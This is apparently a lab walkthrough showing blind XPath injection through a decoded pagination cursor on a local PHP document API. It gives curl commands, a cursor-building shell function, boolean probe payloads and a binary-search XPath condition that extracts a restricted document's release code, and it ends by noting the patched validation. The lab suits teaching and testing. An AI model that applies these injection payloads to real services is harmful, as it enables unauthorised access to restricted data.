# REST-05 · Document feed: blind injection through a pagination cursor

**Goal:** release the restricted DOC-2026-0064 with its per-reset release code.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** `GET http://127.0.0.1:8780/api/v2/documents`.

1. Get a token (see REST-01) and read the first page:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v2/documents?type=policy&limit=5'
   ```

2. Decode `next`, for example `eyJ0IjoicG9saWN5IiwibyI6NX0`: `echo eyJ0IjoicG9saWN5IiwibyI6NX0= | base64 -d` gives
   `{"t":"policy","o":5}`. `type=policy'` is refused (400), but the `t` inside a cursor is used as it is:
   `/registry/document[type='{t}' and @classification!='restricted']`.
3. Build cursors with your own `t` and compare: items mean true, an empty page means false.

   ```bash
   cursor() { python3 -c 'import base64,json,sys; print(base64.urlsafe_b64encode(json.dumps({"t":sys.argv[1],"o":0}).encode()).decode().rstrip("="))' "$1"; }
   curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:8780/api/v2/documents?limit=1&cursor=$(cursor "policy' and 'a'='a")"
   curl -s -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:8780/api/v2/documents?limit=1&cursor=$(cursor "policy' and 'a'='b")"
   ```

4. Extract the 8-character code with a binary search over `ABCDEFGHJKLMNPQRSTUVWXYZ23456789`, using the condition
   `string-length(substring-before('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', substring(/registry/document[@id='DOC-2026-0064']/release/@code,N,1))) < K`
   (about 5 requests per character).
5. Release the document:

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"code":"XXXXXXXX"}' http://127.0.0.1:8780/api/v2/documents/DOC-2026-0064/release
   ```

   The lab is solved.
6. The patched build validates the decoded cursor like the `type` parameter, so an edited cursor is a 400.
